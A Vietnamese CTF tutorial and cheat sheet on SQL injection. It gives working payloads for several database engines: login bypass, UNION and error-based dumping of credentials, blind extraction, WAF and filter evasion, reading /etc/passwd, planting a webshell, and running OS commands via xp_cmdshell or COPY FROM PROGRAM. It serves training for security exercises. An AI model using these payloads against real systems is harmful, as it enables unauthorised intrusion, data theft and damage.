# SQL Injection

SQL injection xảy ra khi dữ liệu bạn gửi lên được **ghép thẳng vào câu truy vấn SQL**. Lúc đó dữ liệu không còn là dữ liệu nữa, nó trở thành một phần của câu lệnh. Bạn có thể đổi điều kiện `WHERE`, nối thêm truy vấn khác, đọc bảng bất kỳ, và trong nhiều trường hợp đọc tệp hay chạy lệnh trên server.

Đây vẫn là một trong những dạng bài phổ biến nhất của CTF Web, từ bài khởi động "vượt trang đăng nhập" đến bài khó kiểu blind có bộ lọc nhiều tầng.

![Cơ chế SQL injection](hinh-anh/co-che-sqli.svg)

> **Môi trường đã chạy thử:** MariaDB 10.11 (tương thích MySQL), PostgreSQL 16, SQLite 3.46, bằng một bộ kiểm thử tự động khoảng 130 payload đặt trong các câu truy vấn mẫu. Payload cho MSSQL và Oracle được đối chiếu từ PayloadsAllTheThings và SQL injection cheat sheet của PortSwigger, chưa chạy thử.

## Mục lục

- [Hiểu nhanh lỗ hổng](#hiểu-nhanh-lỗ-hổng)
- [Dấu hiệu nhận biết](#dấu-hiệu-nhận-biết)
- [Phát hiện nhanh](#phát-hiện-nhanh)
- [Chọn kỹ thuật theo phản hồi](#chọn-kỹ-thuật-theo-phản-hồi)
- [Nhận diện hệ quản trị cơ sở dữ liệu](#nhận-diện-hệ-quản-trị-cơ-sở-dữ-liệu)
- [Vượt trang đăng nhập](#vượt-trang-đăng-nhập)
- [UNION: lấy dữ liệu ngay trên trang](#union-lấy-dữ-liệu-ngay-trên-trang)
- [Error-based: lấy dữ liệu qua thông báo lỗi](#error-based-lấy-dữ-liệu-qua-thông-báo-lỗi)
- [Blind kiểu đúng/sai](#blind-kiểu-đúngsai)
- [Blind dựa trên lỗi có điều kiện](#blind-dựa-trên-lỗi-có-điều-kiện)
- [Blind dựa trên thời gian](#blind-dựa-trên-thời-gian)
- [Stacked queries](#stacked-queries)
- [Đọc, ghi tệp và chạy lệnh](#đọc-ghi-tệp-và-chạy-lệnh)
- [Injection ở những chỗ khó: INSERT, UPDATE, ORDER BY, LIMIT](#injection-ở-những-chỗ-khó-insert-update-order-by-limit)
- [Khi truy vấn tham số hoá vẫn bị lừa (Node.js)](#khi-truy-vấn-tham-số-hoá-vẫn-bị-lừa-nodejs)
- [Second-order SQL injection](#second-order-sql-injection)
- [Vượt bộ lọc](#vượt-bộ-lọc)
- [Lấy flag](#lấy-flag)
- [Luyện tập](#luyện-tập)
- [Tham khảo](#tham-khảo)

Trang riêng cho từng hệ quản trị: [MySQL và MariaDB](MySQL.md), [PostgreSQL](PostgreSQL.md), [SQLite](SQLite.md), [MSSQL](MSSQL.md), [Oracle](Oracle.md).

## Hiểu nhanh lỗ hổng

Giả sử trang tìm sản phẩm được viết thế này:

```python
sql = "SELECT name, price FROM products WHERE name = '" + q + "'"
```

Bạn nhập `Ao thun` thì câu truy vấn bình thường. Nhưng nhập `x' OR '1'='1` thì câu truy vấn thành:

```sql
SELECT name, price FROM products WHERE name = 'x' OR '1'='1'
```

Dấu nháy của bạn đã **đóng chuỗi sớm**, phần còn lại (`OR '1'='1`) trở thành mã SQL. Điều kiện luôn đúng nên trang trả về mọi sản phẩm.

Có hai ngữ cảnh chính bạn cần phân biệt ngay từ đầu:

- **Ngữ cảnh chuỗi**: giá trị nằm trong dấu nháy (`name = '...'`). Bạn phải đóng nháy trước khi chèn mã.
- **Ngữ cảnh số**: giá trị không có nháy (`id = ...`). Bạn chèn mã luôn: `id=1 AND 1=2`.

Cách sửa đúng là dùng **truy vấn tham số hoá** (prepared statement). Khi đó dữ liệu luôn được gửi riêng, không bao giờ bị hiểu là mã. Vì vậy trong CTF, chỗ có lỗi thường là chỗ lập trình viên **không thể** dùng tham số hoá (tên cột trong `ORDER BY`, tên bảng) hoặc lười dùng.

## Dấu hiệu nhận biết

**Tính năng hay dính:** đăng nhập, tìm kiếm, lọc theo danh mục, sắp xếp, xem chi tiết theo `id`, thống kê theo ngày, API nhận tham số lọc, cookie chứa ID theo dõi, và cả header được ghi vào cơ sở dữ liệu (`User-Agent`, `X-Forwarded-For`, `Referer`).

**Thông báo lỗi đặc trưng:**

| Thông báo | Hệ quản trị |
|---|---|
| `You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version` | MySQL, MariaDB |
| `unterminated quoted string at or near`, `syntax error at or near` | PostgreSQL |
| `unrecognized token`, `near "...": syntax error` | SQLite |
| `Unclosed quotation mark after the character string` | MSSQL |
| `ORA-01756: quoted string not properly terminated` | Oracle |

**Hành vi đáng ngờ:** một dấu nháy làm trang lỗi, nhưng hai dấu nháy liền nhau thì trang bình thường trở lại. Đây gần như là dấu hiệu chắc chắn: dấu nháy của bạn đang được hiểu là cú pháp.

## Phát hiện nhanh

Gửi lần lượt, mỗi lần một payload, và so sánh phản hồi với trường hợp bình thường:

| Payload | Ngữ cảnh | Nếu có lỗi, bạn sẽ thấy |
|---|---|---|
| `'` | Chuỗi | Lỗi cú pháp, mã 500, hoặc trang trống |
| `''` | Chuỗi | Trang bình thường trở lại (hai nháy liền nhau là một ký tự nháy hợp lệ) |
| `\` | Chuỗi (MySQL) | Lỗi cú pháp, vì `\` "ăn" mất dấu nháy đóng |
| `' AND '1'='1` và `' AND '1'='2` | Chuỗi | Cặp đầu giống bình thường, cặp sau rỗng |
| `1 AND 1=1` và `1 AND 1=2` | Số | Như trên |
| `2-1` (khi `id=1` là một sản phẩm) | Số | Ra đúng sản phẩm số 1, nghĩa là biểu thức đã được tính |
| `Ao th' 'un` | Chuỗi (MySQL) | Ra sản phẩm "Ao thun": hai chuỗi đứng cạnh nhau được MySQL nối lại |
| `Ao th'\|\|'un` | Chuỗi (PostgreSQL, SQLite, Oracle) | Ra sản phẩm "Ao thun": `\|\|` là phép nối chuỗi |
| `Ao th'+'un` | Chuỗi (MSSQL) | Ra sản phẩm "Ao thun" |
| `name` và `(CASE WHEN 1=1 THEN name ELSE price END)` | Tên cột trong `ORDER BY` | Thứ tự sắp xếp đổi theo điều kiện |

Ba dòng phép nối chuỗi rất đáng nhớ: vừa xác nhận có injection mà **không gây lỗi**, vừa cho biết luôn hệ quản trị.

> **Lưu ý an toàn:** ở các tính năng thay đổi dữ liệu (đổi mật khẩu, cập nhật hồ sơ, xoá), đừng dùng `' OR 1=1-- -`. Nếu nó lọt vào câu `UPDATE` hay `DELETE`, toàn bộ bảng có thể bị sửa hoặc xoá, làm hỏng bài của mọi người. Hãy dùng các phép thử kiểu `AND` hoặc phép nối chuỗi ở trên.

## Chọn kỹ thuật theo phản hồi

Xác nhận có injection rồi, câu hỏi tiếp theo là: **trang trả lại cho bạn cái gì?** Trả lời được câu này là biết ngay nên dùng kỹ thuật nào.

![Chọn kỹ thuật khai thác SQL injection](hinh-anh/chon-ky-thuat.svg)

| Trang trả lại | Kỹ thuật | Tốc độ |
|---|---|---|
| Kết quả truy vấn hiện trên trang | [UNION](#union-lấy-dữ-liệu-ngay-trên-trang) | Nhanh nhất, cả bảng trong một request |
| Thông báo lỗi của cơ sở dữ liệu | [Error-based](#error-based-lấy-dữ-liệu-qua-thông-báo-lỗi) | Nhanh, mỗi request một đoạn dữ liệu |
| Trang khác nhau khi điều kiện đúng hay sai | [Blind đúng/sai](#blind-kiểu-đúngsai) | Khoảng 7 request cho mỗi ký tự |
| Chỉ khác nhau khi có lỗi | [Lỗi có điều kiện](#blind-dựa-trên-lỗi-có-điều-kiện) | Như trên |
| Không khác gì cả | [Thời gian](#blind-dựa-trên-thời-gian), hoặc out-of-band nếu server ra được Internet | Chậm nhất |

Hãy luôn thử từ trên xuống. Nhiều bạn thấy "blind" là lao vào dò thời gian, trong khi trang vẫn in lỗi và error-based xong trong vài request.

## Nhận diện hệ quản trị cơ sở dữ liệu

| Kiểm tra | MySQL, MariaDB | PostgreSQL | SQLite | MSSQL | Oracle |
|---|---|---|---|---|---|
| Phiên bản | `@@version` | `version()` | `sqlite_version()` | `@@version` | `SELECT banner FROM v$version` |
| Nối chuỗi | `CONCAT('a','b')`, `'a' 'b'` | `'a'\|\|'b'` | `'a'\|\|'b'` | `'a'+'b'` | `'a'\|\|'b'` |
| Comment | `-- -` (cần dấu cách sau `--`), `#`, `/* */` | `--`, `/* */` | `--`, `/* */` | `--`, `/* */` | `--` |
| Hàm chờ | `SLEEP(2)` | `pg_sleep(2)` | Không có | `WAITFOR DELAY '0:0:2'` | `dbms_pipe.receive_message(('a'),2)` |
| Danh sách bảng | `information_schema.tables` | `information_schema.tables` | `sqlite_master` | `information_schema.tables` | `all_tables` |
| `SELECT` không cần `FROM` | Được | Được | Được | Được | Không, phải viết `FROM dual` |

Ví dụ: nếu `' AND SLEEP(2)-- -` làm trang chậm 2 giây mà `' AND pg_sleep(2)-- -` thì lỗi, gần như chắc chắn là MySQL hoặc MariaDB.

## Vượt trang đăng nhập

Giả sử câu truy vấn là `SELECT ... FROM users WHERE username='[U]' AND password='[P]'`. Nhập vào ô **tên đăng nhập**:

```text
admin'-- -               đăng nhập thành admin, phần kiểm tra mật khẩu bị biến thành comment
admin'#                  như trên, comment kiểu MySQL (# phải viết %23 nếu gửi trong URL)
' OR 1=1 LIMIT 1-- -     lấy dòng đầu tiên trong bảng, thường là admin
' OR '1'='1              khi không dùng được comment: tự đóng nháy cho cân
admin')-- -              khi câu truy vấn có dấu ngoặc: WHERE (username='[U]')
```

Vì sao `admin'-- -` chứ không phải `admin'--`? MySQL yêu cầu **phải có dấu cách** sau `--` thì mới hiểu là comment. Dấu `-` cuối cùng chỉ để giữ dấu cách đó không bị trình duyệt hay framework cắt mất. PostgreSQL, SQLite thì `--` không cần dấu cách.

**Mẹo dấu gạch ngược (MySQL):** nếu dấu nháy bị escape mà dấu `\` thì không, nhập tên đăng nhập là `\` và mật khẩu là ` OR 1=1-- -`. Câu truy vấn thành:

```sql
WHERE username='\' AND password=' OR 1=1-- -'
```

Dấu `\` làm dấu nháy đóng của tên đăng nhập thành ký tự thường. Chuỗi tên đăng nhập kéo dài tới tận dấu nháy mở của mật khẩu, còn `OR 1=1` lộ ra thành mã.

**Khi ứng dụng tự kiểm tra mật khẩu bằng mã:** nhiều ứng dụng chỉ lấy dòng theo tên đăng nhập, rồi so sánh băm mật khẩu bằng Python, PHP. Lúc này bạn dùng UNION để **tự cung cấp dòng dữ liệu** có băm của mật khẩu do bạn chọn:

```text
' UNION SELECT 1,'admin','202cb962ac59075b964b07152d234b70'-- -
```

`202cb962ac59075b964b07152d234b70` là MD5 của `123`. Bạn đăng nhập bằng mật khẩu `123`. Bạn cần biết số cột và thuật toán băm (đoán từ độ dài: 32 ký tự hex là MD5).

**Băm MD5 dạng thô:** nếu ứng dụng PHP viết `md5($pass, true)` (băm dạng byte thô, không phải hex) rồi ghép vào câu truy vấn, mật khẩu `ffifdyop` sẽ cho ra chuỗi byte bắt đầu bằng `'or'6`. Câu truy vấn thành `password=''or'6...'`, luôn đúng.

## UNION: lấy dữ liệu ngay trên trang

UNION nối kết quả của câu truy vấn bạn viết vào kết quả của câu gốc. Hai câu phải có **cùng số cột** và **kiểu dữ liệu tương thích**.

**Bước 1: đếm số cột.** Tăng dần `ORDER BY` cho tới khi lỗi, hoặc thêm dần `NULL`:

```text
x' ORDER BY 1-- -     bình thường
x' ORDER BY 2-- -     bình thường
x' ORDER BY 3-- -     lỗi "Unknown column '3'"  => có 2 cột
x' UNION SELECT NULL,NULL-- -                   => không lỗi, xác nhận 2 cột
```

`NULL` hợp với mọi kiểu dữ liệu, nên an toàn hơn số hay chuỗi.

**Bước 2: tìm cột hiển thị được chuỗi.** Thay từng `NULL` bằng `'abc'`, xem chữ `abc` hiện ở đâu trên trang.

**Bước 3: làm câu gốc không trả về dòng nào**, để dòng của bạn hiện lên đầu: dùng giá trị không tồn tại (`x'`, `id=-1`).

**Bước 4: lấy dữ liệu.** Ví dụ với MySQL, 2 cột:

```text
x' UNION SELECT database(),user()-- -
x' UNION SELECT GROUP_CONCAT(table_name),2 FROM information_schema.tables WHERE table_schema=database()-- -
x' UNION SELECT GROUP_CONCAT(column_name),2 FROM information_schema.columns WHERE table_name='users' AND table_schema=database()-- -
x' UNION SELECT GROUP_CONCAT(username,0x3a,password SEPARATOR 0x2c),2 FROM users-- -
```

Vì sao phải thêm `table_schema=database()` ở dòng thứ ba? Vì cơ sở dữ liệu hệ thống `performance_schema` cũng có một bảng tên `users`. Khi kiểm thử, bỏ điều kiện này đi thì kết quả lẫn thêm các cột lạ như `USER`, `CURRENT_CONNECTIONS`, rất dễ làm bạn rối.

Hoặc lấy cả bảng lẫn cột trong một lần:

```text
x' UNION SELECT GROUP_CONCAT(table_name,0x3a,column_name SEPARATOR 0x7c),2 FROM information_schema.columns WHERE table_schema=database()-- -
```

`0x3a` là dấu `:` và `0x7c` là dấu `|`, viết dạng hex để khỏi cần dấu nháy.

Vài lưu ý theo hệ quản trị:

- **PostgreSQL** kiểm tra kiểu rất chặt: `UNION SELECT 'a','b'` báo lỗi nếu cột thứ hai là số. Dùng `NULL` cho các cột không cần, và ép kiểu khi cần: `version()::text`.
- **Oracle** bắt buộc có `FROM`: `UNION SELECT NULL,NULL FROM dual`.
- **Trang chỉ hiện một dòng**: gộp tất cả bằng `GROUP_CONCAT` (MySQL, SQLite), `string_agg` (PostgreSQL, MSSQL 2017+), `LISTAGG` (Oracle), hoặc lấy từng dòng bằng `LIMIT 1 OFFSET n`.

## Error-based: lấy dữ liệu qua thông báo lỗi

Khi trang in thông báo lỗi của cơ sở dữ liệu nhưng không in kết quả truy vấn, bạn cố tình gây lỗi sao cho **thông báo lỗi chứa dữ liệu**:

| Hệ quản trị | Payload | Lỗi trả về |
|---|---|---|
| MySQL, MariaDB | `x' AND extractvalue(1,concat(0x7e,(SELECT flag FROM flags)))-- -` | `XPATH syntax error: '~FLAG{...}'` |
| MySQL, MariaDB | `x' AND updatexml(1,concat(0x7e,(SELECT flag FROM flags)),1)-- -` | Như trên |
| PostgreSQL | `x' AND 1=CAST((SELECT flag FROM flags) AS int)-- -` | `invalid input syntax for type integer: "FLAG{...}"` |
| MSSQL | `x' AND 1=CONVERT(int,(SELECT TOP 1 flag FROM flags))-- -` | `Conversion failed when converting the varchar value 'FLAG{...}'` |
| Oracle | `x' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT flag FROM flags WHERE ROWNUM=1))-- -` | `DRG-11701: thesaurus FLAG{...} does not exist` |
| SQLite | Không có cách in dữ liệu qua lỗi | Dùng lỗi có điều kiện (mục dưới) |

`extractvalue` và `updatexml` chỉ in được khoảng 30 ký tự (MariaDB in khoảng 30, MySQL in 32). Dữ liệu dài thì lấy từng đoạn: `SUBSTRING((SELECT flag FROM flags),1,30)`, rồi `SUBSTRING(...,31,30)`.

## Blind kiểu đúng/sai

Trang không in dữ liệu, không in lỗi, nhưng **khác nhau** khi điều kiện đúng hoặc sai. Bạn hỏi từng câu có/không về từng ký tự:

```text
Ao thun' AND ASCII(SUBSTRING((SELECT flag FROM flags),1,1))>69-- -     có kết quả  => ký tự đầu lớn hơn 69
Ao thun' AND ASCII(SUBSTRING((SELECT flag FROM flags),1,1))>70-- -     rỗng        => ký tự đầu là 70, chữ F
```

Hàm cắt chuỗi và lấy mã ký tự theo từng hệ:

| Hệ quản trị | Cắt ký tự thứ `i` | Lấy mã ký tự |
|---|---|---|
| MySQL, MariaDB | `SUBSTRING(x,i,1)`, `MID(x,i,1)` | `ASCII()`, `ORD()` |
| PostgreSQL | `SUBSTRING(x,i,1)` | `ASCII()` |
| SQLite | `substr(x,i,1)` | `unicode()` |
| MSSQL | `SUBSTRING(x,i,1)` | `ASCII()`, `UNICODE()` |
| Oracle | `SUBSTR(x,i,1)` | `ASCII()` |

Một bẫy hay gặp: `LIKE` của MySQL và SQLite **không phân biệt hoa thường**, `'FLAG' LIKE 'flag%'` là đúng. Muốn phân biệt, dùng `LIKE BINARY` (MySQL), `GLOB` (SQLite), hoặc so sánh mã ASCII như trên.

Dò từng ký tự bằng tay rất lâu. Dùng [script tìm kiếm nhị phân](../00-Phuong-Phap/05-Dua-Du-Lieu-Ra-Ngoai.md#script-dò-dữ-liệu-bằng-tìm-kiếm-nhị-phân), khoảng 7 request cho mỗi ký tự.

## Blind dựa trên lỗi có điều kiện

Khi trang giống hệt nhau dù điều kiện đúng hay sai, nhưng **có lỗi thì khác** (ví dụ mã 500), bạn gây lỗi chỉ khi điều kiện đúng:

| Hệ quản trị | Payload (lỗi khi điều kiện đúng) |
|---|---|
| MySQL, MariaDB | `Ao thun' AND IF(1=1,(SELECT table_name FROM information_schema.tables),1)-- -` (lỗi "Subquery returns more than 1 row") |
| MySQL, MariaDB | `Ao thun' AND IF(1=1,exp(710),1)-- -` (lỗi "DOUBLE value is out of range") |
| PostgreSQL | `Ao thun' AND 1=(SELECT CASE WHEN (1=1) THEN 1/(SELECT 0) ELSE 1 END)-- -` |
| SQLite | `Ao thun' AND 1=(CASE WHEN (1=1) THEN abs(-9223372036854775808) ELSE 1 END)-- -` (lỗi "integer overflow") |
| MSSQL | `Ao thun' AND 1=(SELECT CASE WHEN (1=1) THEN 1/0 ELSE 1 END)-- -` |
| Oracle | `Ao thun' AND 1=(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '1' END FROM dual)-- -` |

Thay `1=1` bằng điều kiện thật, ví dụ `ASCII(SUBSTRING((SELECT flag FROM flags),1,1))>69`.

Hai chi tiết nhỏ: với PostgreSQL nên viết `1/(SELECT 0)` thay vì `1/0`, để bộ tối ưu không tính trước phép chia và báo lỗi cả khi điều kiện sai. Với SQLite, `1/0` trả về `NULL` chứ không báo lỗi, nên phải dùng trò tràn số với `abs()`.

## Blind dựa trên thời gian

Khi không có bất kỳ khác biệt nào, bạn bắt cơ sở dữ liệu **chờ** khi điều kiện đúng:

| Hệ quản trị | Payload |
|---|---|
| MySQL, MariaDB | `x' AND (SELECT 1 FROM (SELECT IF(1=1,SLEEP(2),0))a)-- -` |
| PostgreSQL | `x' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(2) ELSE pg_sleep(0) END) IS NOT NULL-- -` |
| MSSQL | `x'; IF (1=1) WAITFOR DELAY '0:0:2'-- -` |
| Oracle | `x' AND 1=(CASE WHEN (1=1) THEN dbms_pipe.receive_message(('a'),2) ELSE 1 END)-- -` |
| SQLite | Không có hàm chờ, hãy dùng lỗi có điều kiện ở mục trên |

Những điều kiểm thử thực tế cho thấy, rất đáng nhớ:

- **`AND SLEEP(2)` có thể không chạy.** Với `x' AND SLEEP(2)-- -`, nếu không dòng nào khớp `name='x'` thì cơ sở dữ liệu không cần tính vế sau, và trang trả về ngay. Hãy dùng một giá trị có tồn tại (`Ao thun' AND SLEEP(2)-- -`) hoặc bọc trong bảng con như bảng trên.
- **`OR SLEEP(2)` chạy cho từng dòng.** Bảng có 2 dòng thì chờ 4 giây, bảng có 1000 dòng thì treo rất lâu. Tương tự với `'||pg_sleep(2)--` của PostgreSQL. Bọc trong bảng con `(SELECT 1 FROM (SELECT SLEEP(2))a)` để chỉ chạy đúng một lần.
- Dùng độ trễ nhỏ (1 đến 2 giây) và kết hợp tìm kiếm nhị phân. Tránh các cách làm chậm bằng tính toán nặng, vì chúng làm chậm cả server của mọi người.

## Stacked queries

Stacked queries là nối thêm câu lệnh thứ hai bằng dấu `;`. Có được hay không phụ thuộc vào **cả hệ quản trị lẫn thư viện kết nối**:

| Hệ quản trị | Hỗ trợ |
|---|---|
| PostgreSQL | Thường được (psycopg2, `pg_query` của PHP gửi được nhiều câu) |
| MSSQL | Được |
| MySQL, MariaDB | Chỉ khi thư viện bật chế độ nhiều câu lệnh (ví dụ `mysqli_multi_query` của PHP). Phần lớn thư viện mặc định không cho |
| SQLite | `execute()` của Python từ chối, `executescript()` thì được. `SQLite3::exec()` của PHP được |
| Oracle | Không |

Khi có stacked queries, bạn làm được nhiều thứ hơn hẳn: thêm tài khoản admin, sửa dữ liệu, và với PostgreSQL thì chạy lệnh hệ điều hành (xem dưới).

## Đọc, ghi tệp và chạy lệnh

| Hệ quản trị | Đọc tệp | Ghi tệp | Chạy lệnh |
|---|---|---|---|
| MySQL, MariaDB | `LOAD_FILE('/etc/passwd')` | `SELECT ... INTO OUTFILE '/var/www/html/x.php'` | Gián tiếp: ghi webshell vào thư mục web |
| PostgreSQL | `pg_read_file('/etc/passwd')` | `COPY (SELECT ...) TO '/tmp/x'` | `COPY t FROM PROGRAM 'id'` |
| SQLite | Không có sẵn | `ATTACH DATABASE '/var/www/html/x.php' AS x` (cần stacked) | Gián tiếp qua webshell |
| MSSQL | `OPENROWSET(BULK 'C:\...', SINGLE_CLOB)` | Nhiều cách | `xp_cmdshell 'whoami'` |

Tất cả đều cần quyền cao (MySQL cần quyền `FILE` và `secure_file_priv` cho phép, PostgreSQL cần quyền superuser hoặc vai trò tương ứng). Bài CTF muốn bạn đi đường này thường cấu hình sẵn. Chi tiết từng hệ nằm trong trang riêng.

## Injection ở những chỗ khó: INSERT, UPDATE, ORDER BY, LIMIT

**Trong câu INSERT** (đăng ký, viết bình luận). Giả sử `INSERT INTO comments(author, content) VALUES ('[tên]', '[nội dung]')`. Nhập vào ô tên:

```text
x',(SELECT flag FROM flags))-- -
```

Câu lệnh thành `VALUES ('x',(SELECT flag FROM flags))-- -', ...)`, nội dung bình luận chính là flag. Nếu truy vấn con đọc **đúng bảng đang được ghi**, MySQL có thể báo lỗi 1093. Khi đó bọc qua bảng dẫn xuất: `(SELECT password FROM (SELECT * FROM users)t WHERE username='admin')`.

**Trong câu UPDATE** (sửa hồ sơ). Giả sử `UPDATE users SET bio='[bio]' WHERE id=[id của bạn]`. Nhập vào ô giới thiệu:

```text
',bio=(SELECT flag FROM flags) WHERE id=5-- -
```

Thay `5` bằng **ID của chính bạn**. Nếu quên mệnh đề `WHERE`, bạn sẽ ghi đè hồ sơ của mọi người dùng. Hãy cực kỳ cẩn thận ở chỗ này.

**Trong ORDER BY** (tham số sắp xếp). Không dùng được UNION, nhưng làm blind rất tốt:

```text
(CASE WHEN (SELECT ASCII(SUBSTRING(flag,1,1)) FROM flags)>69 THEN name ELSE price END)
```

Điều kiện đúng thì sắp theo tên, sai thì sắp theo giá. Với PostgreSQL, hai nhánh phải cùng kiểu: `ELSE CAST(price AS text)`. Bạn cũng có thể gây lỗi trong `ORDER BY` để dùng error-based.

**Trong LIMIT, OFFSET**: PostgreSQL và SQLite cho phép truy vấn con, ví dụ `LIMIT (SELECT CASE WHEN điều_kiện THEN 2 ELSE 1 END)`, số dòng trả về chính là câu trả lời đúng/sai. MySQL chỉ nhận số cố định.

## Khi truy vấn tham số hoá vẫn bị lừa (Node.js)

Thư viện `mysql` của Node.js có một hành vi bất ngờ: khi giá trị đưa vào dấu `?` là một **đối tượng**, nó bị biến thành dạng `cột = giá trị`. Đoạn code trông rất an toàn này:

```js
conn.query('SELECT * FROM users WHERE username = ? AND password = ?',
           [req.body.username, req.body.password])
```

gặp body JSON `{"username": "admin", "password": {"password": 1}}` sẽ sinh ra câu:

```sql
SELECT * FROM users WHERE username = 'admin' AND password = `password` = 1
```

MySQL tính từ trái sang: `password = password` luôn đúng (bằng 1), rồi `1 = 1` cũng đúng. Bạn đăng nhập thành admin mà không cần mật khẩu. Với form urlencoded trên Express 4, gửi `username=admin&password[password]=1` là có đúng đối tượng đó.

Kiểm thử cho thấy thư viện `mysql` 2.18 bị lỗi này, còn `mysql2` 3.26 biến đối tượng thành chuỗi `'[object Object]'` nên không bị. Thấy bài Node.js dùng MySQL thì đáng thử ngay.

## Second-order SQL injection

Dữ liệu được lưu **an toàn** ở bước này, nhưng bị dùng **không an toàn** ở bước sau. Ví dụ kinh điển:

1. Đăng ký tài khoản tên `admin'-- -`. Câu `INSERT` dùng tham số hoá, nên lưu đúng nguyên văn.
2. Tính năng đổi mật khẩu lấy tên người dùng **từ cơ sở dữ liệu** rồi ghép vào câu: `UPDATE users SET password='...' WHERE username='admin'-- -'`.
3. Mật khẩu của admin bị đổi.

Khi một tính năng có vẻ an toàn, hãy nghĩ xem dữ liệu bạn lưu sẽ được dùng ở đâu tiếp theo.

## Vượt bộ lọc

Đọc phần phương pháp chung ở [Vượt bộ lọc](../00-Phuong-Phap/03-Vuot-Bo-Loc.md) trước. Dưới đây là các cách thay thế đã chạy thử:

| Bị chặn | Thay bằng | Ghi chú |
|---|---|---|
| Dấu cách | `/**/`, tab `%09`, `%0a`, `%0c`, `%0d` | Mọi hệ đã thử |
| Dấu cách | `%0b` | Chỉ MySQL, MariaDB |
| Dấu cách | Dấu ngoặc: `x'UNION(SELECT(database()),(user()))#` | MySQL; PostgreSQL thì `x'UNION(SELECT(version()),NULL)--` |
| Dấu nháy | `0x61646d696e`, `CHAR(97,100,109,105,110)` | MySQL |
| Dấu nháy | `$$admin$$`, `CHR(97)\|\|CHR(100)...` | PostgreSQL |
| Dấu nháy | `CAST(X'61646d696e' AS TEXT)`, `char(97,100,...)` | SQLite |
| Dấu phẩy | `UNION SELECT * FROM (SELECT database())a JOIN (SELECT user())b` | Thay cho `UNION SELECT a,b` |
| Dấu phẩy | `SUBSTRING(x FROM 1 FOR 1)`, `LIMIT 1 OFFSET 0` | |
| Dấu bằng | `LIKE`, `BETWEEN 70 AND 70`, `IN (70)`, `REGEXP`, `<>` | |
| `OR`, `AND` | `\|\|`, `&&` | Chỉ MySQL, MariaDB. Ở hệ khác `\|\|` là nối chuỗi |
| Từ khoá | `UnIoN SeLeCt`, `/*!50000UNION*/`, `UNIUNIONON` (khi bộ lọc xoá một lượt) | Comment có phiên bản `/*!...*/` là đặc sản của MySQL |
| Từ khoá `NULL` | `\N` | MySQL, MariaDB |
| Dấu cách giữa số và từ khoá | `1e0UNION SELECT ...` | MySQL hiểu `1e0` là số, ngay sau đó là `UNION` |
| Comment | Tự đóng nháy: `' OR '1'='1` | |
| `information_schema` | `mysql.innodb_table_stats` | MySQL, MariaDB |
| `information_schema` | `pg_catalog.pg_tables` | PostgreSQL |
| Tên cột không biết | Lỗi trùng tên cột, xem [MySQL](MySQL.md#không-có-information_schema) | MySQL, MariaDB |
| Dấu hiệu SQL bị WAF nhận ra | Toán tử JSON: `' AND '{"a":1}'::jsonb @> '{"a":1}'-- -` | PostgreSQL, nhiều WAF không hiểu cú pháp JSON |

Hai mẹo nữa ngoài cú pháp SQL:

- **Đổi chỗ đặt payload**: body JSON thì dùng escape `\u0027` thay cho `'`, body XML thì dùng entity `&#x27;`. WAF đọc dữ liệu thô sẽ không thấy dấu nháy. Xem [Mã hoá và giải mã](../00-Phuong-Phap/04-Ma-Hoa-Va-Giai-Ma.md).
- **Bảng mã so sánh của MySQL**: các collation thông dụng không phân biệt hoa thường và (với kiểu `PAD SPACE`) bỏ qua dấu cách cuối. `'admin' = 'ADMIN'` và `'admin' = 'admin   '` đều đúng. Bài chặn đăng ký tên `admin` có thể bị vượt bằng `ADMIN` hay `admin   `.

## Lấy flag

- Liệt kê **tất cả** các bảng, kể cả ở cơ sở dữ liệu hoặc schema khác. Flag hay nằm ở bảng tên `flag`, `flags`, `secret`, hoặc trong mật khẩu của admin.
- Nếu flag không nằm trong cơ sở dữ liệu, thử đọc tệp: `LOAD_FILE('/flag.txt')` (MySQL), `pg_read_file('/flag.txt')` (PostgreSQL).
- Lấy được mật khẩu admin dạng rõ thì đăng nhập. Dạng băm thì thử bẻ offline hoặc dùng UNION để vượt đăng nhập như mục trên.

## Luyện tập

- [PortSwigger Web Security Academy: SQL injection](https://portswigger.net/web-security/sql-injection) (18 lab, từ cơ bản đến blind, có lab vượt WAF bằng mã hoá XML).
- picoCTF: các bài dạng "SQLiLite", "More SQLi", "SQL Direct" trong picoGym.
- Root-Me: nhóm bài SQL injection (Authentication, String, Numeric, Error, Blind, Time based, Filter bypass, Insert...).

## Tham khảo

- [PayloadsAllTheThings: SQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection)
- [PortSwigger: SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [HackTricks: SQL Injection](https://hacktricks.wiki/en/pentesting-web/sql-injection/index.html)
